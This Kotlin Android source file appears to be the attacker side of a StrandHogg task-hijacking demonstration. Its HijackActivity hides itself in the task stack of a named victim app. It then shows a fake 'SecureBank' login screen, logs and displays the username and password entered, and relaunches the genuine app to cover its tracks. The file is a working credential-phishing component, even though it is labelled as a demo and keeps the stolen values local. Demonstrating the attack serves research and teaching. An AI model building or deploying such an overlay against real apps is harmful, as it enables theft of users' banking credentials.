package com.example.strandhogg_1_attacker

import android.content.Intent
import android.os.Bundle
import android.util.Log
import android.widget.Toast
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.activity.enableEdgeToEdge
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.padding
import androidx.compose.material3.Button
import androidx.compose.material3.Card
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.OutlinedTextField
import androidx.compose.material3.Scaffold
import androidx.compose.material3.Text
import androidx.compose.runtime.Composable
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.text.input.PasswordVisualTransformation
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import com.example.strandhogg_1_attacker.ui.theme.Strandhogg_1_attackerTheme

private const val VICTIM_PACKAGE = "com.example.strandhogg_1_legitimate"

class HijackActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        enableEdgeToEdge()
        setContent {
            Strandhogg_1_attackerTheme {
                Scaffold(modifier = Modifier.fillMaxSize()) { padding ->
                    FakeLoginScreen(Modifier.padding(padding), ::onCredentialsCaptured)
                }
            }
        }
        moveTaskToBack(true)
    }

    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        // Re-armed: park again instead of flashing the old fake login.
        moveTaskToBack(true)
    }

    private fun onCredentialsCaptured(username: String, password: String) {
        Log.w("StrandHoggDemo", "Captured credentials: $username / $password")
        Toast.makeText(this, "Captured (demo only): $username / $password", Toast.LENGTH_LONG).show()

        packageManager.getLaunchIntentForPackage(VICTIM_PACKAGE)?.let {
            it.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            startActivity(it)
        }
        finish()
    }
}

@Composable
fun FakeLoginScreen(modifier: Modifier = Modifier, onSubmit: (String, String) -> Unit = { _, _ -> }) {
    var username by remember { mutableStateOf("") }
    var password by remember { mutableStateOf("") }

    Column(
        modifier.fillMaxSize().padding(24.dp),
        verticalArrangement = Arrangement.Center,
        horizontalAlignment = Alignment.CenterHorizontally
    ) {
        Text("SecureBank", fontSize = 28.sp, color = MaterialTheme.colorScheme.primary)
        Text(
            "Sign in to your account",
            fontSize = 14.sp,
            color = MaterialTheme.colorScheme.secondary,
            modifier = Modifier.padding(bottom = 32.dp)
        )

        Card(Modifier.fillMaxWidth()) {
            Column(Modifier.padding(20.dp), verticalArrangement = Arrangement.spacedBy(16.dp)) {
                OutlinedTextField(
                    value = username,
                    onValueChange = { username = it },
                    label = { Text("Username") },
                    singleLine = true,
                    modifier = Modifier.fillMaxWidth()
                )
                OutlinedTextField(
                    value = password,
                    onValueChange = { password = it },
                    label = { Text("Password") },
                    singleLine = true,
                    visualTransformation = PasswordVisualTransformation(),
                    modifier = Modifier.fillMaxWidth()
                )
                Button(
                    onClick = { onSubmit(username, password) },
                    modifier = Modifier.fillMaxWidth()
                ) {
                    Text("Log in")
                }
            }
        }
    }
}
